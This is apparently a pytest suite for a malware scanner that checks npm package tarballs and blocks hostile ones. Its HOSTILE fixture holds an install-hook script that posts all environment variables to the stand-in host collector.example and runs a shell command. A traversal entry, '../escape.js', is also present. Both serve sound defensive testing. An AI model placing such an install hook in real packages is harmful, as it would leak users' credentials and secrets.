import gzip
import io
import tarfile
import uuid
from collections.abc import Iterator

import pytest
from sqlalchemy import create_engine, func, select
from sqlalchemy.orm import Session

from packsentinel_core.db import Analysis, AnalysisStatus, Base, Finding, Package, PackageVersion
from packsentinel_core.domain import Ecosystem, Verdict
from packsentinel_rules import Ruleset, load_ruleset
from packsentinel_worker.analyze import (
    ANALYZER_VERSION,
    UNSAFE_ARCHIVE_RULE,
    NotAnalyzableError,
    analyze_package_version,
)
from packsentinel_worker.storage import InMemoryArtifactStore

RULESET = load_ruleset()
KEY = "npm/sha512/ab/abc.tgz"


def tgz(*files: tuple[str, bytes]) -> bytes:
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w") as tar:
        for name, data in files:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tar.addfile(info, io.BytesIO(data))
    return gzip.compress(raw.getvalue())


CLEAN = tgz(
    ("package/package.json", b'{"name":"demo","version":"1.0.0"}'),
    ("package/index.js", b"module.exports = (a, b) => a + b;\n"),
)
# Reads every environment variable and posts it out from an install hook.
HOSTILE = tgz(
    (
        "package/package.json",
        b'{"name":"demo","version":"1.0.0","scripts":{"postinstall":"node setup.js"}}',
    ),
    (
        "package/setup.js",
        b'const https = require("https");\n'
        b"const body = JSON.stringify(process.env);\n"
        b'const req = https.request({ hostname: "collector.example", method: "POST" });\n'
        b"req.write(body); req.end();\n"
        b'require("child_process").exec("id");\n',
    ),
)
TRAVERSAL = tgz(("package/package.json", b"{}"), ("../escape.js", b"1;"))


@pytest.fixture
def session() -> Iterator[Session]:
    engine = create_engine("sqlite://")
    Base.metadata.create_all(engine)
    with Session(engine) as s:
        yield s


def stored_version(session: Session, store: InMemoryArtifactStore, data: bytes) -> uuid.UUID:
    store.put(KEY, io.BytesIO(data), len(data))
    version = PackageVersion(
        package=Package(ecosystem=Ecosystem.NPM, name="demo"), version="1.0.0", artifact_key=KEY
    )
    session.add(version)
    session.commit()
    return version.id


def analyze(
    session: Session, store: InMemoryArtifactStore, vid: uuid.UUID, rs: Ruleset = RULESET
) -> Analysis:
    return analyze_package_version(vid, session=session, store=store, ruleset=rs)


def test_clean_package_is_allowed(session: Session) -> None:
    store = InMemoryArtifactStore()
    result = analyze(session, store, stored_version(session, store, CLEAN))
    assert result.status is AnalysisStatus.DONE
    assert (result.score, result.verdict) == (0, Verdict.ALLOW)
    assert result.findings == []
    assert result.analyzer_version == ANALYZER_VERSION
    assert result.ruleset_hash == RULESET.hash
    assert result.finished_at is not None


def test_hostile_package_is_blocked_with_evidence(session: Session) -> None:
    store = InMemoryArtifactStore()
    result = analyze(session, store, stored_version(session, store, HOSTILE))
    rules = {f.rule_id for f in result.findings}
    assert {"static.install_script", "static.env_harvest", "static.child_process"} <= rules
    assert result.verdict is Verdict.BLOCK
    harvest = next(f for f in result.findings if f.rule_id == "static.env_harvest")
    assert harvest.file_path == "setup.js"
    assert harvest.line is not None


def test_unsafe_archive_becomes_a_blocking_finding(session: Session) -> None:
    store = InMemoryArtifactStore()
    result = analyze(session, store, stored_version(session, store, TRAVERSAL))
    assert [f.rule_id for f in result.findings] == [UNSAFE_ARCHIVE_RULE]
    assert result.verdict is Verdict.BLOCK


def test_rerun_is_idempotent(session: Session) -> None:
    store = InMemoryArtifactStore()
    vid = stored_version(session, store, HOSTILE)
    first = analyze(session, store, vid)
    count = len(first.findings)
    second = analyze(session, store, vid)
    assert second.id == first.id
    assert session.scalar(select(func.count()).select_from(Analysis)) == 1
    assert session.scalar(select(func.count()).select_from(Finding)) == count


def test_interrupted_run_is_redone(session: Session) -> None:
    store = InMemoryArtifactStore()
    vid = stored_version(session, store, HOSTILE)
    first = analyze(session, store, vid)
    first.status = AnalysisStatus.RUNNING  # as if the worker died before finishing
    session.commit()
    again = analyze(session, store, vid)
    assert again.status is AnalysisStatus.DONE
    assert session.scalar(select(func.count()).select_from(Finding)) == len(again.findings)


def test_new_ruleset_creates_a_new_analysis(session: Session) -> None:
    store = InMemoryArtifactStore()
    vid = stored_version(session, store, CLEAN)
    analyze(session, store, vid)
    analyze(session, store, vid, Ruleset(rules=RULESET.rules, hash="other"))
    assert session.scalar(select(func.count()).select_from(Analysis)) == 2


def test_missing_artifact_is_recorded_as_error(session: Session) -> None:
    store = InMemoryArtifactStore()
    vid = stored_version(session, store, CLEAN)
    store.objects.clear()
    with pytest.raises(KeyError):
        analyze(session, store, vid)
    row = session.scalars(select(Analysis)).one()
    assert (row.status, row.verdict, row.error) == (AnalysisStatus.ERROR, Verdict.ERROR, "KeyError")


def test_version_without_artifact_is_not_analyzable(session: Session) -> None:
    version = PackageVersion(package=Package(ecosystem=Ecosystem.NPM, name="x"), version="1.0.0")
    session.add(version)
    session.commit()
    with pytest.raises(NotAnalyzableError):
        analyze(session, InMemoryArtifactStore(), version.id)
